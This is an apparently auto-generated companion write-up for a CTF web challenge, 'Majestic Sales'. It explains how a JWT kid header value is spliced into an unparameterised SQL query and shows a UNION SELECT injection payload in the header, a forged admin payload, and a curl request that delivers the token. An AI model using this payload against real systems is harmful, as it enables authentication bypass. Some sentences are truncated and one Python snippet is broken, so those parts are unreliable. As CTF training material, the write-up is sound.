# HTB Morocco Meetups Summer CTF Cup: Majestic Sales

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B14C5942CA107DA`
> Repository: Aymwvn/CTF-Writeups
> Original path: web/htb_majestic-sales/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/htb_majestic-sales/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** _banner.png)
**Difficulty:** medium

## Description

JWT structure (header.payload.signature) — a JSON Web Token is three Base64url-encoded segments joined by dots. The header describes *how* the token is signed (algorithm, key identifier); the payload carries the actual claims (username, tenant, etc.); the signature proves the header+payload weren't tampered with — but only if the verifier is using the *correct* key to check it. The kid (Key ID) header field — a legitimate JWT feature meant for systems that sign tokens with more than one key (key rotation, multi-tenant setups, etc.). The idea is: the token tells the verifier *which* key to check it against. The problem is structural — kid lives in the header, and the header can't be trusted y

## Concept

Reproduce the documented solution for HTB Morocco Meetups Summer CTF Cup: Majestic Sales and recover the flag.

## Objective

Reproduce the documented solution for HTB Morocco Meetups Summer CTF Cup: Majestic Sales and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/6 snippets parsed; none executed.

## Indicators

- Source code review (Node.js/Express) · JWT structure analysis (header/payload/signature) · Identifying JWT kid-based key-confusion vulnerabilities · SQL injection via UNION SELECT

## Tools

curl, python, file

## Phases

### analysis: The vulnerable database lookup

Why this is the whole bug in one function: kid is spliced directly into the SQL string with no parameterization — and the developer's own // TODO: add parametrization comment confirms this was a known, unaddressed gap rather than an accident. Whatever the caller passes as kid becomes part of the query verbatim.

```bash
unzip -p ~/Downloads/web_majestic_sales.zip \
  web_majestic_sales/challenge/database.js | \
  grep -n -A8 -B3 'getAppKey'
```

### analysis: The vulnerable database lookup (command 2)

Why this is the whole bug in one function: kid is spliced directly into the SQL string with no parameterization — and the developer's own // TODO: add parametrization comment confirms this was a known, unaddressed gap rather than an accident. Whatever the caller passes as kid becomes part of the query verbatim.

```javascript
async getAppKey(kid) {
    // TODO: add parametrization
    return new Promise(async (resolve, reject) => {
        try {
            let query = `SELECT * FROM app_config WHERE kid = '${kid}';`;
            resolve(await this.db.get(query));
        } catch(e) {
            reject(e);
        }
    });
}
```

### analysis: Where `kid` actually comes from

The full chain, read left to right: getKid() pulls kid straight out of the *incoming, unverified* JWT → that raw value is handed to db.getAppKey(kid) → whatever secret comes back from that query is the secret used to verify the *same* token. The order of operations is the vulnerability: the app decides which key to trust the token with *before* it has any reason to trust anything about the token. Confirms it plainly: jwt.decode() (not jwt.verify()) just parses the header — no signature check hap

```bash
unzip -p ~/Downloads/web_majestic_sales.zip \
  web_majestic_sales/challenge/middleware/AuthMiddleware.js | \
  grep -n -A18 -B5 'getKid(req.cookies.session)'
```

### analysis: Where `kid` actually comes from (command 2)

The full chain, read left to right: getKid() pulls kid straight out of the *incoming, unverified* JWT → that raw value is handed to db.getAppKey(kid) → whatever secret comes back from that query is the secret used to verify the *same* token. The order of operations is the vulnerability: the app decides which key to trust the token with *before* it has any reason to trust anything about the token. Confirms it plainly: jwt.decode() (not jwt.verify()) just parses the header — no signature check hap

```javascript
return JWTHelper.getKid(req.cookies.session)
    .then(kid => {
        if (kid === undefined) return res.status(500).send(response('kid is missing or doesn\'t exist!'));
        db.getAppKey(kid)
            .then(appKey => {
                if (appKey === undefined) return res.status(500).send(response('No such kid!'));
                JWTHelper.verify(req.cookies.session, appKey.secret)
                    .then(data => {
                        req.data = { username: data.username, tenant: data.tenant };
                        next();
                    })
                    .catch(err => res.status(500).send(response(err.toString())));
            })
            .catch(err => res.status(500).send(err));
    })
    .catch(err => res.status(500).send(response("Something went wrong!")));
```

### analysis: Where `kid` actually comes from (command 3)

The full chain, read left to right: getKid() pulls kid straight out of the *incoming, unverified* JWT → that raw value is handed to db.getAppKey(kid) → whatever secret comes back from that query is the secret used to verify the *same* token. The order of operations is the vulnerability: the app decides which key to trust the token with *before* it has any reason to trust anything about the token. Confirms it plainly: jwt.decode() (not jwt.verify()) just parses the header — no signature check hap

```bash
unzip -p ~/Downloads/web_majestic_sales.zip \
  web_majestic_sales/challenge/helpers/JWTHelper.js | \
  grep -n -A12 -B3 'getKid'
```

### analysis: The authorization check on the other end

Why this matters even though it looks correct: this check is fine *in isolation* — it really does gate the flag behind username === "admin". The problem is entirely upstream: if an attacker can forge a token where the *payload* says "username": "admin" and get it to pass the *signature* check, this line has no way to know the identity is fake.

```bash
unzip -p ~/Downloads/web_majestic_sales.zip \
  web_majestic_sales/challenge/routes/index.js | \
  grep -n -A12 -B5 'user.username === "admin"'
```

### analysis: The authorization check on the other end (command 2)

Why this matters even though it looks correct: this check is fine *in isolation* — it really does gate the flag behind username === "admin". The problem is entirely upstream: if an attacker can forge a token where the *payload* says "username": "admin" and get it to pass the *signature* check, this line has no way to know the identity is fake.

```javascript
router.get('/dashboard', AuthMiddleware, async (req, res, next) => {
    let user = req.data;
    let flag = null;
    if (user === undefined) return res.redirect('/');
    if (user.username === "admin") flag = fs.readFileSync('/flag', 'utf8');
    if (user.tenant === "gr_office") {
        return res.render("DashboardGr.html", {user, flag});
    }
    return res.render('dashboard.html', {user, flag});
});
```

### exploitation: 2. Building the Attack — Forging an Admin Token via the `kid` Injection

The exploitation goal follows directly from the source review: get getAppKey()'s SQL query to return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret. Decoded header: Decoded payload: Breaking down the injected kid value: 999' closes the original quoted string in WHERE kid = '${kid}' UNION SELECT 1,'999','x','x' appends a second result row with four attacker-chosen lite

```python
import base64, json

token = "

h, p, s = token.split('.')

for name, value in [('Header', h), ('Payload', p)]:
    value += '=' * (-len(value) % 4)
    print(f'\n{name}:')
    print(json.dumps(
        json.loads(base64.urlsafe_b64decode(value)),
        indent=2
    ))
```

**Expected:** return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret.

### exploitation: 2. Building the Attack — Forging an Admin Token via the `kid` Injection (command 2)

The exploitation goal follows directly from the source review: get getAppKey()'s SQL query to return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret. Decoded header: Decoded payload: Breaking down the injected kid value: 999' closes the original quoted string in WHERE kid = '${kid}' UNION SELECT 1,'999','x','x' appends a second result row with four attacker-chosen lite

Documented artifact:
{
  "alg": "HS256",
  "kid": "999' UNION SELECT 1,'999','x','x' -- "
}

**Expected:** return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret.

### exploitation: 2. Building the Attack — Forging an Admin Token via the `kid` Injection (command 3)

The exploitation goal follows directly from the source review: get getAppKey()'s SQL query to return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret. Decoded header: Decoded payload: Breaking down the injected kid value: 999' closes the original quoted string in WHERE kid = '${kid}' UNION SELECT 1,'999','x','x' appends a second result row with four attacker-chosen lite

Documented artifact:
{
  "username": "admin",
  "tenant": "gr_office"
}

**Expected:** return a known secret value (instead of the real one) by injecting a UNION SELECT into kid, then sign a brand-new JWT — with username: "admin" in the payload — using that known secret.

### analysis: 3. Delivering the Forged Token

Note on the token value shown: the command above uses a placeholder (YOUR_SUCCESSFUL_TOKEN) rather than the literal forged JWT in the screenshot — the actual token sent isn't visible here, only the fact that the request succeeded and returned the admin dashboard with the flag. The AuthMiddleware chain accepted the forged signature (because the injected kid made it verify against the known 'x' secret), req.data.username came back as "admin" from the payload, and the dashboard route's user.usernam

```bash
curl -s http://{target_ip}:30392/dashboard \
  -H 'Cookie: session=YOUR_SUCCESSFUL_TOKEN'
```

**Expected:** returned the admin dashboard with the flag.

### analysis: 3. Delivering the Forged Token (command 2)

Note on the token value shown: the command above uses a placeholder (YOUR_SUCCESSFUL_TOKEN) rather than the literal forged JWT in the screenshot — the actual token sent isn't visible here, only the fact that the request succeeded and returned the admin dashboard with the flag. The AuthMiddleware chain accepted the forged signature (because the injected kid made it verify against the known 'x' secret), req.data.username came back as "admin" from the payload, and the dashboard route's user.usernam

Documented artifact:
Welcome back admin

**Expected:** returned the admin dashboard with the flag.

## Lessons Learned

- Never let attacker-controlled JWT header metadata decide which key to verify against.
- kid (and alg, in other well-known JWT attacks) live in a part of the token that hasn't been trusted yet by definition — using either to make a security-relevant decision *before* verification inverts the entire point of signing the token in the first place.
- This is a recognized vulnerability family, not a one-off bug in this specific app.
- A developer's own // TODO comment can be the whole finding.
- // TODO: add parametrization sitting directly above the vulnerable line is about as close to a confession as source review gets — grepping for TODO, FIXME, and similar markers is genuinely worth doing early in any source-available engagement.
- Source-available changes the methodology, not just the speed.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `web/htb_majestic-sales/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/htb_majestic-sales/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
